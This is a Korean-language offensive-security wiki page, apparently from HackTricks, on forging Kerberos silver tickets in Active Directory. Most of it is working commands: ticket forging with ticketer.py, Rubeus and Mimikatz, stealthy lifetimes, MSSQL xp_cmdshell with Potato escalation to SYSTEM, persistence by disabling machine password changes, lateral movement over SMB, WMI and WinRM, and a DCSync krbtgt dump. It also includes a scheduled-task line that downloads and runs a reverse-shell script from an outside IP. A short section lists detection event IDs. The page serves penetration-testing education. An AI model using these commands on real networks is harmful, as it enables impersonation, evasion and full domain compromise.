# <span class="translation-source-anchor" id="silver-ticket"></span>실버 티켓

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="silver-ticket-1"></span>실버 티켓

**실버 티켓** 공격은 Active Directory(AD) 환경에서 서비스 티켓을 악용하는 공격입니다. 이 방법은 컴퓨터 계정과 같은 서비스 계정의 **NTLM 해시를 획득**해 TGS(Ticket Granting Service) 티켓을 위조하는 데 의존합니다. 이 위조 티켓을 사용하면 공격자는 네트워크의 특정 서비스에 접근해 **어떤 사용자로든 가장**할 수 있으며, 일반적으로 관리자 권한을 노립니다. 티켓 위조에 AES 키를 사용하면 보안성이 높아지고 탐지 가능성이 낮아진다는 점에 유의해야 합니다.<sup>[[1]](#references)[[2]](#references)</sup>

> [!WARNING]
> 실버 티켓은 krbtgt 계정이 아니라 **서비스 계정의 해시**만 있으면 되므로 골든 티켓보다 탐지하기 어렵습니다. 하지만 대상으로 삼은 특정 서비스에만 사용할 수 있습니다. 게다가 사용자의 비밀번호만 훔치는 것뿐입니다.
또한 **SPN이 있는 계정의 비밀번호**를 탈취하면 해당 비밀번호로 실버 티켓을 만들어 그 서비스에서 어떤 사용자로든 가장할 수 있습니다.

### <span class="translation-source-anchor" id="modern-kerberos-changes-aes-only-domains"></span>최신 Kerberos 변경 사항(AES 전용 도메인)

- **2022년 11월 8일(KB5021131)** 부터 Windows 업데이트는 가능한 경우 서비스 티켓에 기본적으로 **AES 세션 키**를 사용하며, RC4는 단계적으로 폐지하고 있습니다. 도메인 컨트롤러(DC)에서는 2026년 중반까지 RC4가 기본적으로 **비활성화될 예정**입니다. 따라서 실버 티켓에 NTLM/RC4 해시를 사용하는 방식은 `KRB_AP_ERR_MODIFIED` 오류로 점점 더 자주 실패합니다. 대상 서비스 계정의 **AES 키** (`aes256-cts-hmac-sha1-96` / `aes128-cts-hmac-sha1-96`)를 항상 추출하세요.<sup>[[5]](#references)</sup>
- 서비스 계정의 `msDS-SupportedEncryptionTypes`가 AES로 제한된 경우 `/aes256` 또는 `-aesKey`를 사용해 위조해야 합니다. NTLM 해시를 가지고 있어도 RC4(`/rc4` 또는 `-nthash`)는 작동하지 않습니다.<sup>[[6]](#references)</sup>
- gMSA/컴퓨터 계정은 30일마다 키를 교체합니다. 티켓을 위조하기 전에 LSASS, Secretsdump/NTDS 또는 DCsync에서 **현재 AES 키**를 덤프하세요.
- OPSEC: 도구의 기본 티켓 유효 기간은 보통 **10년**입니다. 비정상적으로 긴 유효 기간으로 탐지되지 않도록 현실적인 기간(예: `-duration 600`분)을 설정하세요.<sup>[[6]](#references)</sup>

티켓을 생성할 때는 운영 체제에 따라 서로 다른 도구를 사용합니다:

### <span class="translation-source-anchor" id="on-linux"></span>Linux에서

```bash
# Forge with AES instead of RC4 (supports gMSA/machine accounts)
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SERVICE_PRINCIPAL_NAME> <USER>
# or read key directly from a keytab (useful when only keytab is obtained)
python ticketer.py -keytab service.keytab -spn <SPN> -domain <DOMAIN> -domain-sid <DOMAIN_SID> <USER>

# shorten validity for stealth
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn cifs/<HOST_FQDN> -duration 480 <USER>

export KRB5CCNAME=/root/impacket-examples/<TICKET_NAME>.ccache
python psexec.py <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

### <span class="translation-source-anchor" id="on-windows"></span>Windows에서

```bash
# Using Rubeus to request a service ticket and inject (works when you already have a TGT)
# /ldap option is used to get domain data automatically
rubeus.exe asktgs /user:<USER> [/aes256:<HASH> /aes128:<HASH> /rc4:<HASH>] \
  /domain:<DOMAIN> /ldap /service:cifs/<TARGET_FQDN> /ptt /nowrap /printcmd

# Forging the ticket directly with Mimikatz (silver ticket => /service + /target)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /aes256:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"
# RC4 still works only if the DC and service accept RC4
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /rc4:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"

# Inject an already forged kirbi
mimikatz.exe "kerberos::ptt <TICKET_FILE>"
.\Rubeus.exe ptt /ticket:<TICKET_FILE>

# Obtain a shell
.\PsExec.exe -accepteula \\<TARGET> cmd
```

CIFS 서비스는 피해자의 파일 시스템에 접근하기 위한 일반적인 대상으로 꼽히지만, HOST 및 RPCSS와 같은 다른 서비스도 작업이나 WMI 쿼리에 악용될 수 있습니다.

### <span class="translation-source-anchor" id="example-mssql-service-mssqlsvc--potato-to-system"></span>예: MSSQL 서비스(MSSQLSvc) + Potato를 사용해 SYSTEM 권한 획득

**등록된 정확한 SQL 서비스 SPN**을 소유한 계정의 NTLM 해시(또는 AES 키)가 있다면, 해당 서비스가 위조된 서비스 티켓을 수락할 수 있습니다. 티켓의 서비스 클래스와 호스트 이름은 실제 SPN과 일치해야 합니다. 모든 설치에서 `MSSQLSvc/`를 사용한다고 단정하지 마세요. 또한 주장하는 사용자 ID는 `xp_cmdshell`을 활성화하고 실행하는 데 필요한 권한을 가진 SQL 로그인에 매핑되어야 합니다. 성공한 `xp_cmdshell` 명령은 SQL 서비스 프로세스 ID(또는 sysadmin이 아닌 호출자에 대해 구성된 프록시)로 실행됩니다. 별도의 Potato 경로를 고려하기 전에 해당 **프로세스 토큰**에 `SeImpersonatePrivilege`가 활성화되어 있는지 확인하세요. 서비스 구성이나 SPN만으로는 이를 입증할 수 없습니다.<sup>[[4]](#references)</sup>

```bash
# Forge a silver ticket for MSSQLSvc (AES example)
python ticketer.py -aesKey <SQLSVC_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn MSSQLSvc/<host.fqdn>:1433 administrator
export KRB5CCNAME=$PWD/administrator.ccache

# Connect to SQL using Kerberos and run commands via xp_cmdshell
impacket-mssqlclient -k -no-pass <DOMAIN>/administrator@<host.fqdn>:1433 \
  -q "EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'"
```

- 결과 컨텍스트에 SeImpersonatePrivilege가 있으면(서비스 계정의 경우 대개 그렇습니다) Potato 변형을 사용해 SYSTEM 권한을 획득하세요:

```bash
# On the target host (via xp_cmdshell or interactive), run e.g. PrintSpoofer/GodPotato
PrintSpoofer.exe -c "cmd /c whoami"
# or
GodPotato -cmd "cmd /c whoami"
```

MSSQL 악용 및 xp_cmdshell 활성화에 관한 자세한 내용:

{{#ref}}
abusing-ad-mssql.md
{{#endref}}

Potato 기법 개요:

{{#ref}}
../windows-local-privilege-escalation/roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="available-services"></span>사용 가능한 서비스

| 서비스 유형                               | 서비스 실버 티켓                                                     |
| ------------------------------------------ | -------------------------------------------------------------------------- |
| WMI                                        | <p>호스트</p><p>RPCSS</p>                                                    |
| PowerShell 원격 관리                        | <p>HOST</p><p>HTTP</p><p>운영 체제에 따라 다음 항목도 해당됩니다:</p><p>WSMAN</p><p>RPCSS</p> |
| WinRM                                      | <p>HOST</p><p>HTTP</p><p>경우에 따라 다음 항목을 요청할 수 있습니다: WINRM</p> |
| 예약 작업                            | 호스트                                                                       |
| Windows 파일 공유 및 psexec            | CIFS                                                                       |
| DCSync를 포함한 LDAP 작업           | LDAP                                                                       |
| Windows 원격 서버 관리 도구 | <p>RPCSS</p><p>LDAP</p><p>CIFS</p>                                         |
| 골든 티켓                             | krbtgt                                                                     |

**Rubeus**를 사용하면 다음 매개변수로 이러한 티켓을 **모두 요청**할 수 있습니다:

- `/altservice:host,RPCSS,http,wsman,cifs,ldap,krbtgt,winrm`

### <span class="translation-source-anchor" id="silver-tickets-event-ids"></span>실버 티켓 이벤트 ID

- 4624: 계정 로그온
- 4634: 계정 로그오프
- 4672: 관리자 로그온
- 동일한 클라이언트/서비스에 대해 DC에 앞선 4768/4769 이벤트가 **없는 것**은 위조된 TGS가 서비스에 직접 제시되고 있음을 나타내는 일반적인 징후입니다.
- 티켓 수명이 비정상적으로 길거나 예상치 못한 암호화 유형(도메인에서 AES를 적용하는데 RC4를 사용하는 경우)도 4769/4624 데이터에서 눈에 띕니다.

## <span class="translation-source-anchor" id="persistence"></span>지속성

컴퓨터가 30일마다 암호를 변경하지 않도록 하려면 `HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange = 1`로 설정하거나, `HKLM\SYSTEM\CurrentControlSet\Services\NetLogon\Parameters\MaximumPasswordAge`로 설정할 수 있습니다. 컴퓨터 암호 변경 주기를 나타내도록 30일보다 큰 값으로 설정합니다.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-service-tickets"></span>서비스 티켓 악용

다음 예시에서는 관리자 계정을 가장해 티켓을 가져왔다고 가정하겠습니다.

### CIFS

이 티켓으로 **SMB**를 통해 `C$` 및 `ADMIN$` 폴더에 액세스하고(공유가 노출된 경우) 다음과 같은 방법으로 원격 파일 시스템의 일부 위치에 파일을 복사할 수 있습니다:

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

또한 **psexec**를 사용해 호스트에서 셸을 열거나 임의의 명령을 실행할 수도 있습니다:


{{#ref}}
../lateral-movement/psexec-and-winexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host"></span>호스트

이 권한으로 원격 컴퓨터에 예약된 작업을 만들고 임의의 명령을 실행할 수 있습니다:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### <span class="translation-source-anchor" id="host--rpcss"></span>호스트 + RPCSS

이러한 티켓으로 **피해자 시스템에서 WMI를 실행**할 수 있습니다:

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

다음 페이지에서 **wmiexec에 대한 자세한 정보**를 확인하세요:


{{#ref}}
../lateral-movement/wmiexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host--wsman-winrm"></span>호스트 + WSMAN (WINRM)

컴퓨터에 대한 winrm 액세스 권한이 있으면 **해당 컴퓨터에 액세스**하고 PowerShell을 실행할 수도 있습니다:

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

다음 페이지에서 **winrm을 사용해 원격 호스트에 연결하는 다양한 방법**을 알아보세요:


{{#ref}}
../lateral-movement/winrm.md
{{#endref}}

> [!WARNING]
> 원격 컴퓨터에 액세스하려면 **winrm이 활성화되어 수신 대기 중이어야** 합니다.

### LDAP

이 권한으로 **DCSync**를 사용해 DC 데이터베이스를 덤프할 수 있습니다:

```
mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt
```

다음 페이지에서 **DCSync에 대해 자세히 알아보세요** :


{{#ref}}
dcsync.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Kerberos: 실버 티켓 - ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-silver-tickets)
- [2] [Kerberos (II): Kerberos를 공격하는 방법? - Tarlogic](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [3] [컴퓨터 계정 암호 프로세스 - Microsoft Tech Community](https://techcommunity.microsoft.com/blog/askds/machine-account-password-process/396027)
- [4] [HTB Sendai – 0xdf: 실버 티켓 + Potato 경로](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [5] [KB5021131 Kerberos 강화 및 RC4 지원 중단](https://support.microsoft.com/en-us/topic/kb5021131-how-to-manage-the-kerberos-protocol-changes-related-to-cve-2022-37966-fd837ac3-cdec-4e76-a6ec-86e67501407d)
- [6] [Impacket ticketer.py 현재 옵션(AES/keytab/기간)](https://kb.offsec.nl/tools/framework/impacket/ticketer-py/)

{{#include ../../banners/hacktricks-training.md}}
